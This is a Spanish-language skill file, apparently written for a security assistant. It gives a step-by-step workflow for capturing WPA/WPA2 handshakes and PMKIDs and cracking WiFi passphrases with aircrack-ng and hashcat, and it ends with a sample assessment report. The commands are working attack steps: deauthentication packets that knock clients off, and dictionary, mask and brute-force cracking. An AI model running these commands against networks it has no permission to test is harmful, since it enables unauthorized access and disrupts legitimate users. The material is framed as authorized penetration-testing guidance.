---
name: descifrado-de-contrasenas-wifi-con-aircrack
description: 'Captura handshakes WPA/WPA2 y realiza descifrado de contraseñas sin conexión
  utilizando aircrack-ng, hashcat y ataques de diccionario durante evaluaciones autorizadas
  de seguridad inalámbrica para evaluar la fortaleza de las frases de contraseña y la postura
  de seguridad de la red inalámbrica.

  '
domain: cybersecurity
subdomain: network-security
tags:
- seguridad-red
- wifi
- aircrack-ng
- wpa2
- seguridad-inalambrica
nist_csf:
- PR.IR-01
- DE.CM-01
- ID.AM-03
- PR.DS-02
mitre_attack:
- T1046
- T1040
- T1557
- T1071
- T1591
---
# Realización de descifrado de contraseñas WiFi con Aircrack-ng

## Cuándo usar

- Al evaluar la fortaleza de frases de contraseña WPA/WPA2/WPA3 durante pruebas de penetración inalámbricas autorizadas
- Al probar si las redes inalámbricas utilizan contraseñas débiles o predeterminadas que puedan descifrarse sin conexión
- Al capturar y analizar handshakes de 4 vías para evaluar la seguridad de la autenticación inalámbrica
- Al demostrar los riesgos de WEP, frases de contraseña WPA2 débiles y ataques basados en PMKID a las partes interesadas
- Al validar que las redes inalámbricas empresariales utilicen 802.1X/EAP en lugar de claves precompartidas

**No usar** contra redes inalámbricas sin autorización explícita por escrito, para interrumpir comunicaciones inalámbricas ni para capturar handshakes de redes para las que no tiene permiso de prueba.

## Requisitos previos

- Autorización por escrito que especifique los SSIDs y redes inalámbricas dentro del alcance
- Adaptador inalámbrico compatible con modo monitor e inyección de paquetes (Alfa AWUS036ACH, Alfa AWUS036ACM o similar)
- Kali Linux con la suite aircrack-ng, hashcat y hcxtools instalados
- Diccionarios de contraseñas (rockyou.txt, SecLists o listas personalizadas específicas de la organización)
- Sistema con capacidad GPU para aceleración de hashcat (opcional pero recomendado para diccionarios grandes)

## Flujo de trabajo

### Paso 1: Preparar la interfaz inalámbrica

```bash
# Identify wireless interfaces
iwconfig
# or
iw dev

# Kill interfering processes
sudo airmon-ng check kill

# Enable monitor mode
sudo airmon-ng start wlan0
# Output: monitor mode enabled on wlan0mon

# Verify monitor mode
iwconfig wlan0mon
# Mode should show "Monitor"

# Alternatively, enable monitor mode manually
sudo ip link set wlan0 down
sudo iw dev wlan0 set type monitor
sudo ip link set wlan0 up
```

### Paso 2: Escanear en busca de redes objetivo

```bash
# Scan all channels for access points
sudo airodump-ng wlan0mon

# Output columns:
# BSSID          PWR  Beacons  #Data  CH  ENC   CIPHER  AUTH  ESSID
# AA:BB:CC:DD:EE:FF  -45    120    35   6  WPA2  CCMP    PSK   TargetNetwork

# Identify the target network parameters:
# - BSSID (MAC address of the access point)
# - Channel number
# - Encryption type (WPA2-PSK is the target)
# - Connected clients (in the lower section)

# Focus scanning on the target channel
sudo airodump-ng wlan0mon --channel 6 --bssid AA:BB:CC:DD:EE:FF -w capture
```

### Paso 3: Capturar el handshake de 4 vías WPA2

```bash
# Method 1: Wait for a client to connect naturally
# Keep airodump-ng running and wait for "WPA handshake: AA:BB:CC:DD:EE:FF" message
sudo airodump-ng wlan0mon --channel 6 --bssid AA:BB:CC:DD:EE:FF -w handshake_capture

# Method 2: Deauthenticate a client to force reconnection (active)
# In a separate terminal, send deauth packets to a specific client
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon

# Or deauth all clients (broadcast)
sudo aireplay-ng --deauth 10 -a AA:BB:CC:DD:EE:FF wlan0mon

# Method 3: Capture PMKID from the AP (no client needed)
# Using hcxdumptool
sudo hcxdumptool -i wlan0mon --enable_status=1 -o pmkid_capture.pcapng \
  --filterlist_ap=AA:BB:CC:DD:EE:FF --filtermode=2

# Wait for "PMKID" message, then convert for hashcat
hcxpcapngtool -o pmkid_hash.hc22000 pmkid_capture.pcapng

# Verify handshake was captured
aircrack-ng handshake_capture-01.cap
# Should show: "1 handshake" next to the target BSSID

# Alternative verification with cowpatty
cowpatty -r handshake_capture-01.cap -c
```

### Paso 4: Descifrar con Aircrack-ng (basado en CPU)

```bash
# Crack using rockyou wordlist
aircrack-ng -w /usr/share/wordlists/rockyou.txt -b AA:BB:CC:DD:EE:FF handshake_capture-01.cap

# Use multiple wordlists
aircrack-ng -w /usr/share/wordlists/rockyou.txt,/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000000.txt \
  -b AA:BB:CC:DD:EE:FF handshake_capture-01.cap

# Crack with a specific ESSID
aircrack-ng -w /usr/share/wordlists/rockyou.txt -e "TargetNetwork" handshake_capture-01.cap

# If successful, output shows:
# KEY FOUND! [ password123 ]
```

### Paso 5: Descifrar con Hashcat (acelerado por GPU)

```bash
# Convert capture to hashcat format
# For handshake captures:
hcxpcapngtool -o hashcat_input.hc22000 handshake_capture-01.cap

# Or use aircrack-ng conversion
aircrack-ng handshake_capture-01.cap -j hashcat_input

# Dictionary attack with hashcat
hashcat -m 22000 hashcat_input.hc22000 /usr/share/wordlists/rockyou.txt

# Rule-based attack (transforms dictionary words)
hashcat -m 22000 hashcat_input.hc22000 /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Brute force 8-character numeric passwords
hashcat -m 22000 hashcat_input.hc22000 -a 3 ?d?d?d?d?d?d?d?d

# Combination attack (two wordlists combined)
hashcat -m 22000 hashcat_input.hc22000 -a 1 wordlist1.txt wordlist2.txt

# Mask attack for common patterns (Word + 4 digits)
hashcat -m 22000 hashcat_input.hc22000 -a 3 -1 ?l?u ?1?1?1?1?1?d?d?d?d

# For PMKID-specific hashes
hashcat -m 22000 pmkid_hash.hc22000 /usr/share/wordlists/rockyou.txt

# Show cracked password
hashcat -m 22000 hashcat_input.hc22000 --show
```

### Paso 6: Documentar y limpiar

```bash
# Stop monitor mode
sudo airmon-ng stop wlan0mon

# Restart networking services
sudo systemctl restart NetworkManager

# Generate report
cat > wifi_assessment_report.txt << 'EOF'
WiFi Security Assessment Results
=================================
Target SSID: TargetNetwork
BSSID: AA:BB:CC:DD:EE:FF
Encryption: WPA2-PSK (CCMP)
Channel: 6

Handshake Capture: Successful (Method: Client deauthentication)
Cracking Result: PASSWORD FOUND
Password: [documented securely]
Time to Crack: 3 minutes 47 seconds (rockyou.txt, hashcat GPU)

Recommendation: Change to a passphrase of 15+ characters with mixed case,
numbers, and symbols, or migrate to WPA2/WPA3-Enterprise with 802.1X.
EOF

# Securely handle capture files (contain sensitive authentication material)
sha256sum handshake_capture-01.cap > evidence_hashes.txt
# Transfer to secure evidence storage per engagement agreement
```

## Conceptos clave

| Término | Definición |
|---------|------------|
| **Handshake de 4 vías** | Intercambio de autenticación WPA/WPA2 entre cliente y AP que deriva claves de sesión a partir de la PSK, capturado para descifrado de contraseñas sin conexión |
| **PMKID** | Identificador de Pairwise Master Key incluido en el primer marco EAPOL del AP, que permite descifrar contraseñas sin capturar el handshake completo ni requerir un cliente conectado |
| **Modo monitor** | Modo de interfaz inalámbrica que captura todos los marcos inalámbricos en un canal sin asociarse con ningún punto de acceso |
| **Ataque de desautenticación** | Envío de marcos de gestión 802.11 falsificados para desconectar un cliente del AP, forzando una reconexión que genera un handshake capturable |
| **PSK (Clave precompartida)** | Contraseña estática utilizada por todos los usuarios para autenticarse en una red WPA/WPA2-Personal, vulnerable a ataques de diccionario sin conexión |
| **802.1X/EAP** | Autenticación inalámbrica empresarial mediante RADIUS que proporciona credenciales por usuario, eliminando la vulnerabilidad de contraseña compartida |

## Herramientas y sistemas

- **aircrack-ng suite**: Kit de herramientas completo de seguridad inalámbrica que incluye airodump-ng (captura), aireplay-ng (inyección) y aircrack-ng (descifrado)
- **hashcat**: Descifrador de contraseñas acelerado por GPU compatible con handshakes WPA/WPA2 (modo 22000) con ataques de diccionario, reglas y máscara
- **hcxtools**: Herramientas para capturar PMKID y convertir capturas inalámbricas a formatos compatibles con hashcat
- **hcxdumptool**: Herramienta de captura diseñada específicamente para extracción de PMKID sin requerir desautenticación de clientes
- **cowpatty**: Herramienta de descifrado WPA/WPA2 con soporte para tablas hash precalculadas para ataques de diccionario más rápidos

## Escenarios comunes

### Escenario: Prueba de penetración inalámbrica para una oficina corporativa

**Contexto**: Una empresa de servicios financieros desea evaluar la seguridad de sus redes inalámbricas. Cuentan con tres SSIDs: Corp-WiFi (WPA2-Enterprise para empleados), Guest-WiFi (WPA2-PSK para visitantes) e IoT-WiFi (WPA2-PSK para dispositivos IoT). La evaluación está autorizada para probar las tres redes.

**Enfoque**:
1. Escanear los tres SSIDs e identificar sus BSSIDs, canales y tipos de cifrado
2. Verificar que Corp-WiFi utilice 802.1X/EAP examinando las tramas beacon — confirmado, no hay PSK que descifrar
3. Capturar el handshake de 4 vías para Guest-WiFi desautenticando un dispositivo conectado y capturando la reconexión
4. Ejecutar hashcat con rockyou.txt contra el handshake de Guest-WiFi — contraseña "Welcome2024!" descifrada en 47 segundos
5. Capturar PMKID del punto de acceso IoT-WiFi (sin necesidad de desautenticar clientes) y descifrar con hashcat — contraseña "iot12345" encontrada en 12 segundos
6. Demostrar que las contraseñas de Guest-WiFi e IoT-WiFi son débiles y fácilmente descifrables
7. Recomendar migrar Guest-WiFi a un portal cautivo con contraseñas por sesión y fortalecer IoT-WiFi a una frase de contraseña de 20+ caracteres

**Errores comunes**:
- Enviar exceso de tramas de desautenticación que interrumpan a usuarios inalámbricos legítimos fuera del alcance de la prueba
- No usar un adaptador inalámbrico que admita la banda de frecuencia de la red objetivo (2.4 GHz vs 5 GHz)
- Intentar descifrar redes WPA3-SAE con captura tradicional de handshake (SAE es resistente a ataques sin conexión)
- Ejecutar descifrado en GPU en sistemas compartidos sin monitorear la temperatura ni el consumo de energía

## Formato de salida

```
## Wireless Security Assessment Report

**Assessment Date**: 2024-03-15
**Location**: Corporate Office, Building A

### Network Inventory

| SSID | BSSID | Encryption | Auth | Channel | Crackable |
|------|-------|------------|------|---------|-----------|
| Corp-WiFi | AA:BB:CC:11:22:33 | WPA2 | 802.1X | 36 | N/A (Enterprise) |
| Guest-WiFi | AA:BB:CC:44:55:66 | WPA2 | PSK | 6 | YES - 47 seconds |
| IoT-WiFi | AA:BB:CC:77:88:99 | WPA2 | PSK | 1 | YES - 12 seconds |

### Findings

**Finding 1: Weak Guest-WiFi Password (High)**
- Password: "Welcome2024!" (cracked via dictionary in 47 seconds)
- Present in rockyou.txt top 100,000 entries
- Shared among all visitors with no rotation policy

**Finding 2: Trivial IoT-WiFi Password (Critical)**
- Password: "iot12345" (cracked in 12 seconds)
- Default-pattern password providing access to IoT device network
- No network segmentation between IoT-WiFi and corporate resources

### Recommendations
1. Migrate Guest-WiFi to captive portal with per-session credentials
2. Change IoT-WiFi to 20+ character random passphrase with quarterly rotation
3. Implement network segmentation isolating IoT VLAN from corporate resources
4. Consider WPA3-SAE for PSK networks to prevent offline cracking
5. Enable 802.11w Protected Management Frames to prevent deauth attacks
```
